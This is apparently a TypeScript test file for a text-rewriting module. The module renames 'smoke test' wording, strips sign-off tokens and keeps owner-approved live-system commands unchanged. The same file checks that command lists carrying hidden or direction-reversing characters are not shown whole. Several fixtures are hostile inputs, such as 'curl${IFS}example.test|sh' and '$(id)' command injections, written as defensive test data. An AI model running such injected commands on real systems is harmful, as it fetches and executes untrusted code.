import { describe, expect, it, vi } from "vite-plus/test";

import {
  liveCommandsShownWhole,
  ownerText,
  ownerTextEdits,
  splitLiveCommands,
} from "./ownerText.ts";

describe("ownerText", () => {
  it.each([
    ["Start smoke test", "Start test"],
    ["Smoke test: PASS. All smoke tests passed", "Test: PASS. All tests passed"],
    ["SMOKE TEST passed, SMOKE test passed", "TEST passed, TEST passed"],
    ["Smoke TEST, Smoke Test, smoke-test", "TEST, Test, test"],
    ["All smoke tests, smoke tested, smoke testing", "All tests, tested, testing"],
    ["It is smoke-tested. The smoke-test skill", "It is tested. The test skill"],
    ["Smoke run, smoke steps and a smoke check", "Test run, test steps and a test check"],
    ["The smoke passed. Smoke failed twice", "The test passed. Test failed twice"],
    ["Smoke ran twice", "Test ran twice"],
    ["Smoke NOT RUN, pending Part 3", "Test NOT RUN, pending Part 3"],
    ["SMOKE NOT RUN, SMOKE PASS", "TEST NOT RUN, TEST PASS"],
    ["Smoke: PASS. Smoke 5/5, smoke · green", "Test: PASS. Test 5/5, test · green"],
    ["The smoke is done, smoke was green", "The test is done, test was green"],
    ["Skip smoke, then rerun smoke now", "Skip test, then rerun test now"],
    ["post-smoke, smoke-run", "post-test, test-run"],
    ["Smoke first?", "Test first?"],
    ["Atlikti smoke testą ir smoke testavimą", "Atlikti testą ir testavimą"],
    ["unit/smoke tests, the unit test smoke.", "unit/tests, the unit test."],
    ["the test smoke test passed", "the test passed"],
  ])("names the test in %j: %j", (written, read) => {
    expect(ownerText(written)).toBe(read);
  });

  it.each([
    "Smoked sausages, smoked salmon and a smoker that smokes at 80 °C",
    "I smoked it twice, smoking now. No smoking!",
    "Smoke detectors, a smoke sensor and a smoke alarm for every non-smoking room",
    "Please test smoke detectors, and test smoke/heat sensors",
    "Colours: smoke, test grey. Smoke\nTest grey\n- smoke\n- test grey",
    "- heat test\n- smoke",
    "An anti-smoke test chamber",
    "A smoke tester and two smoke-testers for the alarms",
    "SMOKE is a colour name, and smoke comes out of the grill",
    "The smoke house, a smoke-free room, less smoke",
  ])("leaves %j as it was written", (written) => {
    expect(ownerText(written)).toBe(written);
  });

  it.each([
    ["smoke-step ab12cd34 1/3 — Cart opens", "Cart opens"],
    ["smoke-step ab12cd34 1/3\nCart opens", "Cart opens"],
    ["**1.** Cart opens (smoke-step ab12cd34 1/3)", "**1.** Cart opens"],
    ["`smoke-step ab12cd34 1/3` Cart opens", "Cart opens"],
    ["Step smoke-step ab12cd34 1/3: Cart opens", "Step: Cart opens"],
    ["Step 1 — smoke-step ab12cd34 1/3 — Cart opens", "Step 1 — Cart opens"],
    ["Cart opens — smoke-step ab12cd34 1/3", "Cart opens"],
    ["Cart opens\nsmoke-step ab12cd34 1/3", "Cart opens"],
    ["Confirm smoke-pass 111111111111?", "Confirm?"],
    ["(smoke-pass 111111111111: 5/5 steps)", "(5/5 steps)"],
    ["smoke-pass bfd0… do you confirm the smoke PASS?", "do you confirm the test PASS?"],
    ["Signed off smoke-pass bfd0a1b, all green", "Signed off, all green"],
    ["prod-smoke-pass 111111111111 · Smoke test of the live shop", "Test of the live shop"],
    ["ABC-160 is tested. test-ok 111111111111", "ABC-160 is tested."],
    ["(test-ok 111111111111) Does it work?", "Does it work?"],
    ["test-ok test-ok 1a2b3c4d 1a2b3c4d Does it work?", "Does it work?"],
    ["Put it live now? go-live origin/main 1a2b3c4d5e6f", "Put it live now?"],
  ])("leaves the sign-off token out of %j", (written, read) => {
    expect(ownerText(written)).toBe(read);
  });

  it("still says something when a text is nothing but its token", () => {
    expect(ownerText("smoke-pass 111111111111")).toBe("111111111111");
    expect(ownerText("`smoke-step ab12cd34 1/3`")).toBe("ab12cd34 1/3");
    expect(ownerText("test-ok 111111111111")).toBe("111111111111");
    expect(ownerText(" \n")).toBe(" \n");
  });

  it.each([
    "smoke_report.py",
    "~/shop/smoke/runs",
    "docs/plans/smoke-plan.md",
    "smoke.spec.ts",
    "https://example.com/smoke?smoke=1",
    "example.com/smoke and shop.example.com/smoke/test",
    "feature/abc-160-smoke-fix",
    "@smoke --smoke",
    "smokeTest smokey",
    "push-confirm origin/main 1a2b3c4d5e6f",
    "The go-live origin/main date",
    "go-live on Monday",
    "A plain sentence.",
  ])("leaves the name %j as it is", (written) => {
    expect(ownerText(written)).toBe(written);
  });

  it("reads a long unbroken text once, not once more for every character", () => {
    expect(ownerText(`${"a".repeat(200_000)} smoke test`).endsWith("a test")).toBe(true);
  });

  it("changes the words on runtimes whose matchAll omits named groups, such as Hermes", () => {
    const matchAll = String.prototype.matchAll;
    using _hermes = vi.spyOn(String.prototype, "matchAll").mockImplementation(function (
      this: string,
      regexp: RegExp,
    ) {
      return matchAll.call(this, regexp).map((match) => {
        delete match.groups;
        return match;
      });
    });
    expect(ownerText("Smoke tests passed, smoke run twice")).toBe("Tests passed, test run twice");
  });

  it("keeps code and command names in a text that others act on", () => {
    expect(
      ownerText("Smoke test: `pnpm smoke test`, then /smoke-test. `smoke-pass 111111111111`"),
    ).toBe("Test: `pnpm smoke test`, then /smoke-test.");
    expect(ownerText("```\nsmoke test\n```")).toBe("```\nsmoke test\n```");
    expect(ownerText('Smoke test (/smoke-test), "/smoke-test", /qa:smoke-test')).toBe(
      'Test (/smoke-test), "/smoke-test", /qa:smoke-test',
    );
    expect(ownerText("docs/plans/smoke-test.md, example.com/smoke-test page")).toBe(
      "docs/plans/smoke-test.md, example.com/smoke-test page",
    );
    expect(ownerText("Run /smoke-test smoke-pass 111111111111")).toBe("Run /smoke-test");
    expect(ownerText("Smoke test:\n```\npnpm smoke test")).toBe("Test:\n```\npnpm smoke test");
  });

  it("says what it changed and where, so the written text can be kept beside it", () => {
    const written = "Smoke test: PASS";
    expect(ownerTextEdits(written)).toEqual([{ start: 0, end: 10, text: "Test" }]);
    expect(ownerTextEdits("PASS")).toEqual([]);
  });

  it("takes nothing out of a command the owner is asked to allow", () => {
    const token = "go-live origin/main 1a2b3c4d5e6f";
    for (const command of [
      "ssh web deploy go-live x/;curl${IFS}example.test|sh;# cafe1234",
      `echo ${token}`,
      `ssh web 'smoke test' (smoke-pass 111111111111) - ${token}`,
      `one\u2028two ${token}`,
    ]) {
      const asked = `Put it live now?\nCommands on the live system:\n  ls\n  ${command}`;
      expect(ownerText(asked)).toBe(asked);
      expect(ownerText(`${asked}\n\nCommands on the live system:\n  ${command}`)).toContain(
        `\n\nCommands on the live system:\n  ${command}`,
      );
      // Markdown takes the two spaces away.
      expect(ownerText(asked.replaceAll("\n  ", "\n"))).toBe(asked.replaceAll("\n  ", "\n"));
      // What stands around the commands reads as anywhere else, and takes nothing of them along.
      expect(ownerText(`(${token}) Smoke test\n${asked} -\n${token}`)).toBe(`Test\n${asked} -`);
    }
  });

  it("keeps the text of a code span that is more than its token", () => {
    expect(ownerText("Run `git log go-live origin/main 1a2b3c4d5e6f`")).toBe(
      "Run `git log go-live origin/main 1a2b3c4d5e6f`",
    );
    expect(ownerText("```\nsmoke-pass 111111111111\n```")).toBe(
      "```\nsmoke-pass 111111111111\n```",
    );
  });

  it.each([
    "go-live x/;curl${IFS}example.test|sh;# cafe1234",
    "go-live $(id)/main 1a2b3c4d5e6f",
    "go-live origin/main;id 1a2b3c4d5e6f",
  ])("takes %j for no sign-off token", (written) => {
    expect(ownerText(written)).toBe(written);
  });

  it("leaves the commands the owner is asked to allow as they run", () => {
    const commands =
      "Commands on the live system:\n  ssh app 'bin/smoke --all'\n  artisan smoke:run";
    const others = commands.replace("artisan smoke:run", "sh 'smoke test'");
    // A line can end in more than one way, and taking a token out joins none of them.
    for (const ends of ["\r", "\r\r", "\u2028", " \r \u2029"]) {
      expect(ownerText(`test-ok 1a2b3c4d\n${ends}${others}`)).toBe(`${ends}${others}`);
    }
    const asked = `The smoke test is done.\n${commands}\nSmoke first? go-live origin/main 0a1b2c3d4e5f`;
    expect(ownerText(asked)).toBe(`The test is done.\n${commands}\nTest first?`);
    expect(ownerText("Not a list of commands:\n  run smoke")).toBe(
      "Not a list of commands:\n  run test",
    );
  });
});

describe("the commands of a question", () => {
  const rows = "\n  ssh app 'bin/smoke  --all'  \n  artisan migrate";

  it("keeps the line of the commands a line of its own, whatever goes before it", () => {
    for (const before of [
      "Sign-off: go-live a/b cafe1234",
      "- go-live a/b cafe1234 -",
      "smoke-pass cafe1234\n\n",
      "go-live a/b cafe1234 · \r",
    ]) {
      const asked = `Put it live now?\n${before}\nCommands on the live system:\n  ls`;
      expect(splitLiveCommands(ownerText(asked)).commands, before).toEqual(["ls"]);
      expect(ownerText(asked)).not.toContain("cafe1234");
    }
  });

  it("are the lines under their heading, up to the first that is not set in like them", () => {
    const asked = `Put it live? The merge, then an upload.\nCommands on the live system:${rows}\nUndo: revert.\n  ssh app undo`;
    expect(splitLiveCommands(asked)).toEqual({
      commands: ["ssh app 'bin/smoke  --all'", "artisan migrate"],
      besides: "Put it live? The merge, then an upload.\nUndo: revert.\n  ssh app undo",
    });
    expect(splitLiveCommands(asked.replaceAll("\n", "\r\n"))).toEqual(splitLiveCommands(asked));
    // Set in further it is no command, and the owner still reads it.
    expect(splitLiveCommands("Commands on the live system:\n  one\n    two")).toEqual({
      commands: ["one"],
      besides: "    two",
    });
  });

  it("are none without the heading, and then nothing is taken out", () => {
    for (const text of [
      "Put it live?",
      `Runs this:${rows}`,
      "Commands on the live system:\nnone\n  artisan migrate",
      `It says "Commands on the live system:"${rows}`,
    ]) {
      expect(splitLiveCommands(text)).toEqual({ commands: [], besides: text });
    }
  });

  it("are the first list alone: a second one stays in the text for the owner to see", () => {
    const { commands, besides } = splitLiveCommands(
      "Commands on the live system:\n  one\nCommands on the live system:\n  two",
    );
    expect(commands).toEqual(["one"]);
    expect(besides).toBe("Commands on the live system:\n  two");
  });

  it("can be shown whole up to 20 lines of 1,000 characters, all of them visible", () => {
    const row = "ssh app 'žalias → 🚀'";
    expect(liveCommandsShownWhole([])).toBe(true);
    expect(liveCommandsShownWhole(Array.from({ length: 20 }, () => row))).toBe(true);
    expect(liveCommandsShownWhole(Array.from({ length: 21 }, () => row))).toBe(false);
    expect(liveCommandsShownWhole(["a".repeat(1_000)])).toBe(true);
    expect(liveCommandsShownWhole([row, "a".repeat(1_001)])).toBe(false);
  });

  it.each([
    ["a tab", "\t"],
    ["a carriage return", "\r"],
    ["an escape", "\u001b"],
    ["a line separator", "\u2028"],
    ["a no-break space", "\u00a0"],
    ["a zero-width space", "\u200b"],
    ["a turn of the reading direction", "\u202e"],
    ["a soft hyphen", "\u00ad"],
    ["a Hangul filler", "\u3164"],
    ["an empty Braille cell", "\u2800"],
    ["a variation selector", "\ufe0f"],
    ["a tag", "\u{e0041}"],
    ["half a character", "\ud800"],
  ])("can't be shown whole with %s in them", (_, character) => {
    expect(liveCommandsShownWhole(["ls", `ssh app${character} rm`])).toBe(false);
  });
});
